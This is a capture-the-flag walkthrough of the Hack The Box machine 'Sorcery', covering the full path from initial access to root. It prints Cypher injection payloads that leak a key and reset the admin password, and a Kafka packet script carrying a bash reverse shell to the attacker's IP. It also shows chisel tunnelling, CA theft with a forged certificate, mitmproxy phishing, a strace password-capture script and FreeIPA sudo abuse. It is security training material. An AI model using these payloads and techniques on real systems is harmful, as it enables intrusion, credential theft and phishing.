# Sorcery

> Imported from `/mnt/hgfs/CTF/HTB/Sorcery.pdf`
> Category: `web`

## Page 1

https://app.hackthebox.com/machines/Sorcery




IP


  10.10.11.73


Domains/Hosts


  sorcery.htb git.sorcery.htb think.sorcery.htb kafka




Nmap Results

## Page 2

Add sorcery.htb to hostfile


 echo '10.10.11.73 sorcery.htb' | sudo tee -a /etc/hosts




    Info

 ✅ Summary of Exploitation Chain:
 Cypher Injection → Vendor → Admin → Kafka RCE → Container Shell → MITM Phish → User Shell → Screen Dump → Admin Shell → Strace Docker → User
 Creds → FreeIPA Misconfig → Root




Web Enumeartion
  Whe Navigating to https://sorcery.htb/

## Page 3

At our repo whe found the Link: https://git.sorcery.htb/nicole_sullivan/infrastructure




 There is a new Subdomain git.sorcery.htb whe add to our hostfile


echo '10.10.11.73 git.sorcery.htb' | sudo tee -a /etc/hosts


 Navigate to https://git.sorcery.htb/nicole_sullivan/infrastructure/src/branch/main/backend/src/db/models/user.rs and check the code

## Page 4

Bug

## Page 5

The repository exposes the source code of the web application, which is developed in Rust. Notably, it interfaces with a Neo4j database that leverages
the Cypher query language. This is a significant indicator, suggesting the possibility of a Cypher Injection vulnerability.



🔍 Code Explanation (in brief):
 1. UserPrivilegeLevel Enum:
       Represents user roles: Client, Seller, Admin, each with a numeric value.
       Implements Serialize and Deserialize manually to convert roles into integers and vice versa.
 2. User Struct (with #[derive(Model, Debug, Deserialize)]):
       Represents a user with fields: id, username, password, and privilege_level.
       privilege_level is marked as #[transient] which means it isn't stored in the database directly but loaded via fetch_privilege_level() and saved via
       save_privilege_level().
 3. Privilege State Management:
       Uses a global PRIVILEGES store (probably a Mutex<HashMap>) to track privileges by user ID.
       fetch_privilege_level() retrieves a user's role from memory.
       save_privilege_level() updates the in-memory map.




⚠️Why It Might Be Vulnerable to Cypher Injection:
Even though the vulnerability doesn't appear directly in this snippet, here's why this code suggests the possibility of Cypher Injection:

 4. Use of #[derive(Model)]:
   This likely generates code that interacts with the Neo4j database using Cypher queries. If any of these queries interpolate untrusted user input (e.g.
   username, password, or id) directly into a query string without proper escaping or parameterization, Cypher Injection becomes a risk.
 5. Lack of Input Sanitization:
   No visible safeguards here around input data like username or id, which might be used in Cypher MATCH or WHERE clauses elsewhere in the codebase.
 6. Custom Fetch/Save Logic:
   While privilege_level is fetched and saved via Rust-side logic, any other part of the model (especially username/password) might be queried through raw
   Cypher, which—if improperly handled—can be exploited.

## Page 6

Cypher Injection
  Register a new User on https://sorcery.htb/auth/register
  Go in the Store and click on view on a Product to se the Product ID




    Info

  We discovered a store endpoint within the application that accepts a product ID as input. This could be a potential injection point, allowing us to
  test for Cypher query injection vulnerabilities.



Payload1 Leaking the registration_key

## Page 7

Note

Payload 1: Extracting the registration_key

We identified that the application exposes a store endpoint that accepts a product ID. Our objective here is to tamper with the backend Cypher query
to return unintended data — specifically, the registration_key stored in a Config node.




   Original product ID:
   88b6b6c5-a614-486c-9d51-d255f47efb4f
   Injection Payload (decoded):
   "}) OPTIONAL MATCH (c:Config) RETURN result { .*, description: coalesce(c.registration_key, result.description) }//

This payload:

   Closes the original Cypher query’s structure,
   Appends an OPTIONAL MATCH to search for a Config node,
   Then modifies the output to overwrite the description field with c.registration_key, if found.
   Encoded URL (injected):

https://sorcery.htb/dashboard/store/88b6b6c5-a614-486c-9d51-
d255f47efb4f%22%7D%29%20OPTIONAL%20MATCH%20%28c%3AConfig%29%20RETURN%20result%20%7B%20.%2A%2C%20description%3A%20coalesc
e%28c.registration_key%2C%20result.description%29%20%7D%2F%2F

## Page 8

Navigate again to https://sorcery.htb/auth/register
Use the Registration Key dd05d743-b560-45dc-9a09-43ab18c7a513 that whe got before and registred a new User again

## Page 9

Whe got Vendor access now

## Page 10

Payload 2: Changing the Admin Password

    Info

## Page 11

Privilege Escalation to Admin

After gaining Vendor access, we leverage the same vulnerable injection point to escalate our privileges by resetting the password of the admin user
and logging in.

To do this, we first generate a new Argon2id hash for our chosen password locally using the argon2 CLI tool. This hashed password will then be used in
our injection payload to overwrite the admin’s credentials in the database.



 Generating Argon2id Hash for Password Injection


echo -n "P@ssw0rd123" | argon2 somesalt -id -t 2 -m 15 -p 1




 We craft a Cypher injection payload to update the admin’s password and confirm the change in a single request. It locates the admin user, sets the new
 hash, and updates the description field to show a success message. The payload is then URL-encoded and sent.


"}) WITH result MATCH (u:User {username: 'admin'}) SET u.password =
'$argon2id$v=19$m=32768,t=2,p=1$c29tZXNhbHQ$TwnvITHeonF5W7P/GQH0sLr+yntWG4LeIZkd7sNFxwE'
RETURN result { .*, description: 'admin password updated' } //


 Open https://www.urlencoder.org/ in Browser and URL-encode the Payload

## Page 12

Here whe add the Payload to Changing the Admin Password


https://sorcery.htb/dashboard/store/88b6b6c5-a614-486c-9d51-d255f47efb4


 Finish Payload


https://sorcery.htb/dashboard/store/88b6b6c5-a614-486c-9d51-d255f47efb4f%22%7D%29%20WITH%20result%20MATCH%20%28u%3AUser%20%7Busername%3A%20%27a



 1. First Login again as normal User
 2. Then copy the Payload in Browser Tab to change Admin PW




 Logout from you normal Account and Restart the Browser and login again with you changed Admin PW


User= admin
PW= P@ssw0rd123

## Page 13

Now whe Admin




WebAuthn Bypass and Kafka RCE

## Page 14

First Install bitwarden in Firefox Browser
Bitwarden Password Manager – Get this Extension for 🦊 Firefox (en-US)
Navigate to https://sorcery.htb/dashboard/profile
Enroll a Passkey and SAVE it in bitwarden


  Note

## Page 15

**After SAVE the Passkey in bitwarden LOGOUT and Login via Passkey at
https://sorcery.htb/auth/passkey

## Page 16

Then Navigate to https://sorcery.htb/dashboard/debug
Now we gain access to the Debugging and DNS sections of the admin panel

## Page 17

In DNS section press Force Re-Fetch the result should be like this

## Page 18

Kafka
   Bug

 Obtaining a Shell through Kafka Abuse

## Page 19

The debug functionality reveals a Kafka service, likely accessible on the default port 9092. By sending a crafted message to the "update" topic, we can exploit this
  to trigger a reverse shell.

  Using the provided Python script, we set the value variable to contain our reverse shell payload, which gets delivered as part of the Kafka message.



Python Script for Kafka Packet
   First add kafka to hostfile


 echo '10.10.11.73 kafka' | sudo tee -a /etc/hosts


kafka.py


 import struct, zlib, binascii

 topic = b"update"
 value = b"bash -c 'bash -i >& /dev/tcp/10.10.16.x/4444 0>&1'"

 def msg(v):
     body = struct.pack(">BBi", 0, 0, -1)
     body += struct.pack(">i", len(v)) + v
     crc = zlib.crc32(body) & 0xffffffff
     return struct.pack(">I", crc) + body

 # Build message set
 mset = struct.pack(">q", 0)
 mset += struct.pack(">i", len(msg(value)))
 mset += msg(value)

 # Build produce request data
 pdata = struct.pack(">i", 0)
 pdata += struct.pack(">i", len(mset)) + mset

 # Build topic data
 tdata = struct.pack(">h", len(topic)) + topic

## Page 20

tdata += struct.pack(">i", 1) + pdata

 # Build body
 body = struct.pack(">h", 1)
 body += struct.pack(">i", 10000)
 body += struct.pack(">i", 1) + tdata

 # Build header
 hdr = struct.pack(">hhih", 0, 0, 42, 3) + b"dbg"

 # Build final packet
 pkt = struct.pack(">i", len(hdr) + len(body)) + hdr + body

 # Print as hex
 print(binascii.hexlify(pkt).decode())



   Lets run the script


 python3 kafka.py




Output


 00000077000000000000002a000364626700010000271000000001000675706461746500000001000000000000004c000000000000000000000040e6da04370000ffffffff00000


   Open a listener to the Port you was choise in the kafka script


 pwncat-cs -lp 4444

## Page 21

Important

Add host kafka and Port 9092 and in Data Field the Output from kafka.py Script
Then click on Send

## Page 22

Boom whe got a revshell back to our Listener




Lateral Movement via MITM and Phishing inside Container
    Info

  We're currently operating with a shell as the app user within a container. To proceed, we need to pivot from the container to access other parts of
  the internal network and eventually gain access to a user account on the host system.



Pivoting Setup

1. Internal Network Recon:

  We begin by enumerating internal services accessible from within the container




2. DNS Poisoning:

## Page 23

Within the container, we update its DNS settings to our tun0 IP (this will be useful for later stages of the attack)

3. SOCKS5 Tunnel:

  We will use chisel to create a reverse SOCKS5 tunnel from the container back to our attacker machine
  Host Chisel at local Mashine


 python3 -m http.server 80


  And Upload Chisel to the Container


 python3 -c 'import urllib.request; open("chisel",
 "wb").write(urllib.request.urlopen("http://10.10.16.x/chisel").read())'


  On our Attack Mashine (Server)


 ./chisel server --port 5555 --reverse --socks5




  Making Chisel Executable


 chmod +x chisel


  On Target Container (Client)


 ./chisel client 10.10.16.x:5555 R:socks

## Page 24

Man-in-the-Middle (MITM) Attack

1. Retrieving Root CA Certificates via Tunnel and Proxychains
Using our established tunnel and proxychains, we access the internal FTP server to download the organization's Root CA certificates. To find the correct
internal IP for the FTP host, use the command:


  proxychains -q curl ftp://172.19.0.5/pub/RootCA.key -o RootCA.key
  proxychains -q curl ftp://172.19.0.5/pub/RootCA.crt -o RootCA.crt




2. Create a Fake Certificate:

   Generate a private key for think.sorcery.htb.


  openssl genrsa -out think.sorcery.htb.key 2048


   Create a certificate signing request (CSR) with the desired CN.

## Page 25

openssl req -new -key think.sorcery.htb.key -out think.sorcery.htb.csr -subj "/CN=think.sorcery.htb"


  Remove the passphrase from the internal CA’s private key (if needed) password= password


 openssl rsa -in RootCA.key -out RootCA.unenc.key


  Sign the CSR using the internal Root CA to generate a valid certificate. password= password


 openssl x509 -req -in think.sorcery.htb.csr -CA RootCA.crt -CAkey RootCA.key -CAcreateserial -out think.sorcery.htb.crt -days 365


  Combine the key, cert, and CA chain into a single .pem file for use.


 cat think.sorcery.htb.key think.sorcery.htb.crt RootCA.crt > think.sorcery.htb.pem




3. Setup mitmproxy :

  We launch mitmproxy in reverse proxy mode, listening on port 443. It uses our forged certificate to impersonate git.sorcery.htb and forwards all traffic
  to the real server, capturing and logging all intercepted data.`**


 sudo mitmproxy --mode reverse:https://git.sorcery.htb --certs think.sorcery.htb.pem --ssl
 insecure -p 443


  We use proxychains with swaks to send a crafted phishing email from nicole_sullivan@sorcery.htb to tom_summers@sorcery.htb. The message, sent
  through the internal mail server on port 1025, includes a malicious link to our fake login page hosted at https://think.sorcery.htb/user/login, aiming
  to capture Tom's credentials.


 sudo proxychains -q swaks --to tom_summers@sorcery.htb --from nicole_sullivan@sorcery.htb --server 172.19.0.2 --port 1025 --data "Subject: Urge

## Page 26

After some Time whe got an Output in our mitmproxy

## Page 27

mitmproxy captures the credentials as Tom logs in.


 User= tom_summers
 PW= **********




User Flag 🏁
  Whe use this creds to Login via SSH


 ssh tom_summers@10.10.11.73

## Page 28

Get the User Flag 🏁


 cat /home/tom_summers/user.txt




PRIVESC
    Info

 While enumerating the system as tom_summers, we discover an interesting file: Xvfb_screen0, which appears to be a screen buffer from a Virtual
 Framebuffer (Xvfb) session. We transfer the file to our machine and convert it into a readable image for analysis.



  We run the following command to search the entire filesystem for the Xvfb_screen0 file, suppressing permission errors:


 find / -type f -name "Xvfb_screen0" 2>/dev/null

## Page 29

Copying the Xvfb Screen Buffer to Our Machine


 scp tom_summers@10.10.11.73:/xorg/xvfb/Xvfb_screen0 .


 Converting the Xvfb Screen Buffer to an Image


convert xwd:Xvfb_screen0 output.png


 Opening the Converted Screenshot


xdg-open output.png


 Now whe got the creds of tom_summers_admin


user= tom_summers_admin
PW= **********

## Page 30

User tom_summers_admin
  Now Login as tom_summers_admin


 ssh tom_summers_admin@10.10.11.73


  Check sudo rights


 sudo -l

## Page 31

Bug

  Summary: Privilege Escalation via Tracing docker login

  As tom_summers_admin, we have sudo rights to run docker login and strace as the user rebecca_smith. Here's how we abuse this:

      docker login prompts for credentials — the password is read very early.
      strace lets us monitor system calls like read, which can capture the password as it's entered.
      Since manually starting strace is too slow to catch early input, we use a script:
           It runs docker login in the background.
           Then it waits until the process is started (pgrep detects it).
           Once found, strace is attached immediately to capture input system calls, including the password entry.

  This setup allows us to extract rebecca_smith’s password by intercepting it as it’s read during login.



get_creds.sh


 #!/bin/bash
 sudo -u rebecca_smith /usr/bin/docker login &
 pid=""
 while [ -z "$pid" ]; do
   pid=$(pgrep -u rebecca_smith -f "/usr/bin/docker login")
 done
 sudo -u rebecca_smith /usr/bin/strace -s 128 -p $pid -f -e trace=read

## Page 32

Create the Credential Capture Script Bash Skript


 nano get_creds.sh




  Making the Credential Capture Script Executable


 chmod +x get_creds.sh


  Run the Credential Capture Script


 ./get_creds.sh


  Whe got the Creds of rebecca_smith


 User= rebecca_smith
 PW= **********




User rebecca_smith

## Page 33

Important

After retrieving rebecca_smiths credentials, we execute pspy64 to observe system processes and scheduled tasks in real time. While monitoring the
logs, `we spot a recurring cron job that automatically resets the credentials for the user ash_winter**,` indicating a potential privilege escalation vector or
persistence mechanism worth exploiting.



 Cange the User to rebecca_smith


su rebecca_smith


 Whe need to host pspy64 on our Mashine


python3 -m http.server 80


 Go in tmp dir


cd /tmp


 Download pspy64


wget http://10.10.16.x/pspy64


 Making pspy64 Executable


chmod +x pspy64


 Filtering pspy64 Output for Credential Clues


./pspy64 | grep -Ei "pass|ipa|txt"


 **Whe got the Pw of User `ash_winter

## Page 34

User= ash_winter
 PW= **********




User ash_winter
  Login as User ash_winter


 ssh ash_winter@sorcery.htb


    Note

  On your first login, you might be required to reset the password. Simply follow the prompt to set a new one, then log in again using the updated
  credentials.

## Page 35

1. Privilege Escalation via FreeIPA Misconfiguration

    Bug

  We find that the user ash_winter lacks direct sudo permissions but has access to the ipa CLI tool, which is used to manage FreeIPA identities.
  Critically, ash_winter is allowed to modify their own group memberships and sudo rules — a serious misconfiguration.

  Using this, we add ash_winter to a privileged rule, effectively escalating their access to gain administrative capabilities.



  We exploit the misconfiguration by adding ash_winter to a privileged group and sudo rule using the ipa command
  This grants ash_winter elevated permissions, allowing us to execute commands as root.

## Page 36

ipa group-add-member sysadmins --users=ash_winter
 ipa sudorule-add-user allow_sudo --users=ash_winter




  To apply these new policies immediately, we restart the SSSD service.


 sudo /usr/bin/systemctl restart sssd


2. Become Root

    Note

  With the updated permissions in place, we log out and back in as ash_winter to apply the new group memberships. Once the session refreshes, we can
  leverage the assigned sudo rights to escalate and gain root access.

## Page 37

Root Flag 🏁💀
  Whe Get the root Flag 🏁


 cat /root/root.txt




Attack Chain

## Page 38

Info

🧠 Initial Recon & Cypher Injection
1. Target Domain: https://sorcery.htb
2. Source Code Discovery:
   On git.sorcery.htb, we find Rust backend code interacting with Neo4j using Cypher.
3. Vulnerability Identified:
  The application accepts user-controlled input in Cypher queries → potential Cypher Injection.




🔓 Phase 1 – Leaking the Registration Key
4. Injection Point:
   Product detail endpoint on /dashboard/store/{id}.
5. Payload Injected:
  A Cypher query that leaks the registration_key from a Config node via the description field.
6. Result:
   We extract the key and register as a Vendor.




🔐 Phase 2 – Escalating to Admin
7. Argon2 Hash Generation:
   We generate a new password hash using the argon2 CLI.
8. New Payload Injected:
  Cypher query that sets the admin user’s password to our hash.
9. Login:
   We now successfully log in as admin.




🐚 Phase 3 – RCE via Kafka

## Page 39

10. Access Debug Panel:
    Now as admin, we gain access to the debug section.
11. Reverse Shell via Kafka:
       Kafka listens on port 9092.
       We send a malicious payload to the update topic using a custom Python script.
       The Kafka consumer executes the payload → Reverse Shell as app inside container.




🔄 Phase 4 – Container Pivot & MITM
12. Pivot:
    Modify DNS inside container → points to attacker machine (e.g., tun0).
13. Chisel Tunnel:
    Upload and run Chisel to create a reverse SOCKS5 proxy tunnel.
14. Internal FTP Access via Proxychains:
    Download internal Root CA certificate + key.




🕵️‍♂️ Phase 5 – Phishing via MITM
15. Create Fake Certificate:
    Signed by internal CA for think.sorcery.htb.
16. Launch mitmproxy:
    Reverse proxy for git.sorcery.htb using fake cert.
17. Send Phishing Email:
   Use swaks + proxychains to send a fake login link to tom_summers.
18. Credential Capture:
    MITM intercepts Tom’s login → we get tom_summers creds.




🧍 Phase 6 – User Shell & Credential Theft

## Page 40

19. SSH as tom_summers:
    Log in, retrieve User Flag.
20. Xvfb Screen Dump:
    Find & extract Xvfb_screen0, convert to image → reveals tom_summers_admin credentials.
21. Login as tom_summers_admin.




🧪 Phase 7 – Strace Docker Abuse
22. sudo Rights Check:
   We can run docker login and strace as rebecca_smith.
23. Use Script (get_creds.sh):
    Attach strace early enough to capture rebecca_smith’s password.




📆 Phase 8 – Cron Job Discovery
24. Login as rebecca_smith.
25. Run pspy64:
    Discover a cron job resetting ash_winter’s credentials.
26. Monitor Output:
    Extract password for ash_winter.




🧙 Phase 9 – FreeIPA Privilege Escalation
27. Login as ash_winter.
28. Use ipa CLI:
       Add self to sysadmins group.
       Add self to allow_sudo rule.
29. Apply Changes:
    Restart SSSD and relogin.

## Page 41

👑 ROOT
30. Gain Root via Sudo:
    sudo -i as ash_winter → escalate to root.
31. Capture Root Flag:

   cat /root/root.txt
